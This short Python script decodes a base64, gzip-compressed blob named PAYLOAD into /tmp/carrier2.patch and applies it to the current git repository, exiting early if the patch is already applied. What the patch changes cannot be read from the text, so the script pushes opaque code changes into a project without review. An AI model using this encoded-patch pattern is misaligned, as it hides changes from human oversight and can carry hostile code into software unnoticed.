import base64, gzip, subprocess, sys
PAYLOAD = "H4sICNx8ImsCA2NhcnJpZXIyLnBhdGNoAKVUbU/bQAz+3l9hVQK1tE1a6KC0hHUdVJNWKCJD01T1wyVx0hvJXXS5VETT/vucF15Ugti0+3KWz36ex7Edj/s+9HoB18DML1J7/aC67A2PjAicOm+DCw8f4PRwNPTYwDCGo5MPx+jAoN8/Hg4bvV6vHq3R6XTeQJxOoTcYnI66g0PolMYRkDPRTHMXZsvlAuY3n5lSHFXr2r5gmsHBgUz17KoL17atFRdB5Qmls+u7kBHjot2A3fMIpdAFC2ZXt+hK5c2lahFG/+Gwf9InrLvFoj2pS37k8GPuUX6O8hFWq6cHFobSXQMXXH/nepNzjfMgFK70KGB8bd99m4/K6MvKuYYxCB7WEn5SimVwEBNZwUlsxe3KKJYChU5sjJliGr1ZVsKOp02zmWNOV+tJo7eLyX1oxYYrU6Hh3IIh7O/DKl4N1hCiCPRmXTmOnhxt+NXo7MKYJiyky0JbS8UCBO6RGO5TuxLYsC0CE4BRrDPwil6MSf/YPHOoWecmqTdYHIdozHmIN0puKV0ZLwFN0+eedSbODViKMAO9QciTIUoTDQ5CrDAhSuO1tHcrzAuCuuNE9J2dSUlkQZ4zyfUX9tF6Up8VVHNqy1S5SLFJYbwTfYvMyyj4x6X9RmQ+V3cJqgv0WRrqJN8O4THlvXSuIUG9dH6iq8ck35fqK2Y0AuW6VVwzKe8jpu6N7aBZNxP5WbSmTbcMrwqw9qbF0FkZJuBkGhNrL0xp6BMituR9s1sFdqGVioQHAj0IpQjaTmSUn5q2qPNfZHknCqOcojzqX/hfvxDe0xthVjbtVd5m2plmMbTN9hs9eSm81DZ9lkaCnOJnRJ6/AaB+BmhRPTLcksDnwuqSfwOGCdLk/gGrjJmyxQUAAA=="
data = gzip.decompress(base64.b64decode(PAYLOAD))
open("/tmp/carrier2.patch", "wb").write(data)
chk = subprocess.run(["git", "apply", "--reverse", "--check", "/tmp/carrier2.patch"])
if chk.returncode == 0:
    print("already applied"); sys.exit(0)
r = subprocess.run(["git", "apply", "--verbose", "/tmp/carrier2.patch"])
sys.exit(r.returncode)
